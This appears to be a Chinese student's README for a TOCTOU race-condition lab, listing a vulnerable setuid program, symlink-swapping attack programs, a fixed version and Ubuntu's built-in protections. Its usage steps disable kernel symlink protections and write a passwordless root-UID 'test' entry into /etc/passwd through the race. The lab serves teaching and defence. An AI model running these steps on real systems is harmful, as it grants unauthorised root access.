# 竞态条件漏洞实验代码说明

姓名:陈思妍  学号:2023141420127

| 文件 | 对应任务 | 说明 |
| --- | --- | --- |
| vulp.c | 任务 1 / 2.B | 存在 TOCTOU 竞态条件漏洞的 setuid 程序(无 sleep) |
| vulp_sleep.c | 任务 2.A | 在 access() 与 fopen() 之间加入 sleep(10) 的模拟版本 |
| attack.c | 任务 2.B | 基础版攻击程序,在 /dev/null 与 /etc/passwd 之间反复切换符号链接 |
| attack2.c | 任务 2.B 改进 | 用 renameat2(RENAME_EXCHANGE) 原子交换 /tmp/XYZ 与 /tmp/ABC |
| vulp_fixed.c | 防护一 | 最小权限原则修复版:seteuid(getuid()) 放弃 root 并检查 fopen 返回值 |
| attack_process.sh | 任务 2.B | 循环运行 vulp 并监控 /etc/passwd 是否被修改 |
| input.txt | 任务 2 | 要写入密码文件的 test 帐户记录 |

## 使用方法

```bash
# 0. 关闭防护
sudo sysctl -w fs.protected_symlinks=0
sudo sysctl -w fs.protected_regular=0

# 1. 编译漏洞程序并设置 setuid
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp

# 2. 任务 2.A:模拟慢速机器
gcc vulp_sleep.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
ln -sf /dev/null /tmp/XYZ
echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp
# 在 10 秒内另开终端执行:ln -sf /etc/passwd /tmp/XYZ

# 3. 任务 2.B:真实攻击
gcc vulp.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
gcc attack.c -o attack
chmod +x attack_process.sh
# 终端 A:./attack
# 终端 B:./attack_process.sh

# 4. 改进版攻击
gcc attack2.c -o attack2
# 终端 A:./attack2   终端 B:./attack_process.sh

# 5. 防护一:最小权限原则
gcc vulp_fixed.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
# 再次运行 ./attack2 与 ./attack_process.sh,观察攻击失败

# 6. 防护二:Ubuntu 内置保护
gcc vulp.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
sudo sysctl -w fs.protected_symlinks=1
# 再次运行 ./attack2 与 ./attack_process.sh,观察 No permission 与 Segmentation fault
```
